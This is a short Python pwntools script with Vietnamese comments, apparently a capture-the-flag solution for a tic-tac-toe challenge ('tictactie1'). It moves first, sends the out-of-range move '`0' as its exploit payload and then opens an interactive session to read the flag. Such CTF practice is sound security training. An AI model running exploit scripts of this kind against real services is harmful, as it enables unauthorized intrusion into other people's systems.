from pwn import *

context.log_level = 'info'

if args.REMOTE:
    p = remote('ctf.csd.lol', 6969)
else:
    p = process('./tictactie1')

def exploit():
    try:
        # 1. Gửi 'y' để đi trước
        # Thay vì chờ chính xác cả câu dài, chỉ chờ cụm "(y/n):" cho an toàn
        # Hoặc dùng p.recv() để đọc hết những gì server ném ra lúc đầu
        log.info("Dang doi prompt chon di truoc...")
        
        # Đọc đến khi thấy dấu hỏi hoặc dấu hai chấm
        output = p.recvuntil(b": ", timeout=5) 
        if b"(y/n)" not in output:
            log.warning("Output server hoi la, coi chung co Proof of Work!")
        
        p.sendline(b"y")

        # 2. Gửi payload exploit
        log.info("Dang doi luot di...")
        # Tương tự, chờ dấu : của dòng "Your move (a1-c3): "
        p.recvuntil(b": ", timeout=5)
        
        log.info("Dang gui Payload...")
        p.sendline(b"`0") 

        # 3. Chuyển sang interactive ngay lập tức
        # Không dùng recvuntil để chờ flag nữa, vì server có thể gửi chậm
        # Interactive sẽ giúp bạn thấy ngay kết quả
        p.interactive()
        
    except EOFError:
        log.error("Server dong ket noi bat ngo!")
    except Exception as e:
        log.error(f"Loi: {e}")

if __name__ == "__main__":
    exploit()